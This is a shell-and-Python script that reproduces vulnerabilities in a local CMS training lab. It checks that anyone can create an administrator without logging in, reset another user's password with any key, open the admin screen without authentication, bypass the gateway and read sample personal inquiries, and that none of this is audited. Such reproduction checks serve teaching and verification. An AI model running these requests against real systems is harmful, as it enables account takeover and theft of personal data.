#!/usr/bin/env bash
# main（脆弱性のある構成）で、公表された構造を教材として再現する。
# 1件でも期待と違えば終了コード 1 で止まる。最後に ALL VULNERABILITY REPRODUCTION CHECKS PASSED を出す。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-24440}"
DIRECT_PORT="${LAB_DIRECT_PORT:-24441}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-multisite-cms-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

# HTTP の小さな道具（リダイレクトを追わない・プロキシを使わない・クッキーを自分で持つ）
cat > "$TMP_DIR/labhttp.py" <<'PY'
import json, urllib.error, urllib.request
from http.cookies import SimpleCookie

class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None

_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect)

class Client:
    def __init__(self, base):
        self.base = base
        self.cookies = {}

    def call(self, method, path, body=None):
        data = None if body is None else json.dumps(body).encode("utf-8")
        req = urllib.request.Request(self.base + path, data=data, method=method)
        if data is not None:
            req.add_header("Content-Type", "application/json")
        if self.cookies:
            req.add_header("Cookie", "; ".join("%s=%s" % kv for kv in self.cookies.items()))
        try:
            with _OPENER.open(req, timeout=10) as resp:
                status, headers, raw = resp.status, resp.headers, resp.read()
        except urllib.error.HTTPError as e:
            status, headers, raw = e.code, e.headers, e.read()
        for sc in headers.get_all("Set-Cookie") or []:
            c = SimpleCookie()
            c.load(sc)
            for k, m in c.items():
                self.cookies[k] = m.value
        return status, raw.decode("utf-8", "replace")
PY

echo "=== [0] Waiting for ${SERVICE_ID} on ${BASE_URL}/ready ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if [[ -n "$resp" ]] && printf '%s' "$resp" > "$TMP_DIR/ready.json" \
     && python3 - "$TMP_DIR/ready.json" "$SERVICE_ID" <<'PY' 2>/dev/null
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
sys.exit(0 if d.get("service") == sys.argv[2] else 1)
PY
  then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: ${SERVICE_ID} did not answer on ${BASE_URL}/ready (another service on this port, or not started)" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_cms -q -t -A -c "SELECT count(*) FROM cms_audit_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "ERROR: could not read cms_audit_logs (got '${pre_logs}')" >&2
  exit 1
fi

echo "=== [1] Account creation without login on the public entrance (unauthorized administrator account) ==="
PYTHONPATH="$TMP_DIR" python3 - "$BASE_URL" "$TMP_DIR/run.json" <<'PY'
import json, secrets, sys
from labhttp import Client

base, out = sys.argv[1], sys.argv[2]
anon = Client(base)

# 正の対照：管理 API そのものは、ログインなしでは 401 を返す（全部が素通しなのではない）
st, _ = anon.call("GET", "/cms-api/users")
if st != 401:
    sys.exit(f"FAIL: expected GET /cms-api/users without login to be 401 on main, got {st}")

ghost = "ghost_" + secrets.token_hex(4)
ghost_pw = "gp-" + secrets.token_hex(8)
st, body = anon.call("POST", "/cms-api/users",
                     {"username": ghost, "password": ghost_pw, "role": "administrator"})
if st != 201:
    sys.exit(f"FAIL: expected unauthenticated account creation to succeed (201) on main, got {st} {body[:200]}")

attacker = Client(base)
st, body = attacker.call("POST", "/cms-api/login", {"username": ghost, "password": ghost_pw})
if st != 200:
    sys.exit(f"FAIL: expected the created account to log in, got {st}")
st, body = attacker.call("GET", "/cms-api/me")
if st != 200 or json.loads(body).get("role") != "administrator":
    sys.exit(f"FAIL: expected the created account to be administrator, got {st} {body[:200]}")
st, body = attacker.call("GET", "/cms-api/users")
names = [u.get("username") for u in json.loads(body).get("users", [])] if st == 200 else []
if ghost not in names or "lab_admin" not in names:
    sys.exit(f"FAIL: expected the created administrator to list accounts, got {st}")
print(f"REPRODUCED [1]: no-login POST /cms-api/users created administrator '{ghost}', which logged in and listed {len(names)} accounts.")

print("=== [1b] Password rewrite of an existing account with an arbitrary reset key ===")
new_pw = "np-" + secrets.token_hex(8)
st, body = Client(base).call("POST", "/cms-api/users/lab_editor/password",
                             {"new_password": new_pw, "reset_key": "anything-" + secrets.token_hex(2)})
if st != 200:
    sys.exit(f"FAIL: expected arbitrary reset key to rewrite lab_editor password (200), got {st} {body[:200]}")
st_new, _ = Client(base).call("POST", "/cms-api/login", {"username": "lab_editor", "password": new_pw})
st_old, _ = Client(base).call("POST", "/cms-api/login", {"username": "lab_editor", "password": "lab-editor-demo-pass"})
if st_new != 200 or st_old != 401:
    sys.exit(f"FAIL: expected new password to work (200) and original to fail (401), got {st_new}/{st_old}")
print("REPRODUCED [1b]: lab_editor password was rewritten without login; the original password no longer works.")

print("=== [2] Admin screen on the public entrance without any additional authentication ===")
st, body = Client(base).call("GET", "/cms-admin/")
if st != 200 or 'id="lab-cms-admin-screen"' not in body:
    sys.exit(f"FAIL: expected /cms-admin/ to be shown without extra authentication (200), got {st}")
print("REPRODUCED [2]: /cms-admin/ is shown to anyone on the public entrance (no extra authentication in front).")

st, body = attacker.call("GET", "/cms-api/inquiries")
if st != 200 or "鈴木 一郎" not in body or "090-0000-0031" not in body:
    sys.exit(f"FAIL: expected the created administrator to read inquiry name/phone, got {st}")
n = len(json.loads(body).get("inquiries", []))

json.dump({"ghost": ghost, "inquiries": n}, open(out, "w", encoding="utf-8"))
PY

ghost="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["ghost"])' "$TMP_DIR/run.json")"
n_inq="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["inquiries"])' "$TMP_DIR/run.json")"

direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" 2>/dev/null || true)"
printf '%s' "$direct_resp" > "$TMP_DIR/direct.json"
if ! python3 - "$TMP_DIR/direct.json" "$SERVICE_ID" <<'PY' 2>/dev/null
import json, sys
d = json.load(open(sys.argv[1], encoding="utf-8"))
sys.exit(0 if d.get("service") == sys.argv[2] else 1)
PY
then
  echo "FAIL: expected the app to answer directly on 127.0.0.1:${DIRECT_PORT} (bypassing the gateway)" >&2
  exit 1
fi
echo "REPRODUCED [2b]: the app is also published directly on 127.0.0.1:${DIRECT_PORT}, bypassing the gateway."

echo "=== [3] Data reach: inquiries and DB role ==="
db_role="$(docker compose exec -T db psql -U postgres -d lab_cms -q -t -A -c "SELECT role FROM cms_users WHERE username = '${ghost}';")"
if [[ "$db_role" != "administrator" ]]; then
  echo "FAIL: expected ${ghost} to be stored as administrator, got '${db_role}'" >&2
  exit 1
fi
is_super="$(docker compose exec -T app python3 -c 'import os,psycopg; c=psycopg.connect(os.environ["DATABASE_URL"]); print(c.execute("SELECT usesuper FROM pg_user WHERE usename=current_user").fetchone()[0])')"
if [[ "$is_super" != "True" ]]; then
  echo "FAIL: expected cms_app to be SUPERUSER on main, got '${is_super}'" >&2
  exit 1
fi
echo "REPRODUCED [3]: the unauthorized administrator read ${n_inq} inquiries with names and phone numbers; DB role cms_app is SUPERUSER."

echo "=== [4] Audit trail of account operations ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_cms -q -t -A -c "SELECT count(*) FROM cms_audit_logs;")"
if [[ "$post_logs" != "$pre_logs" ]]; then
  echo "FAIL: expected no new audit rows on main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED [4]: account creation, password rewrite and logins left 0 new rows in cms_audit_logs."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
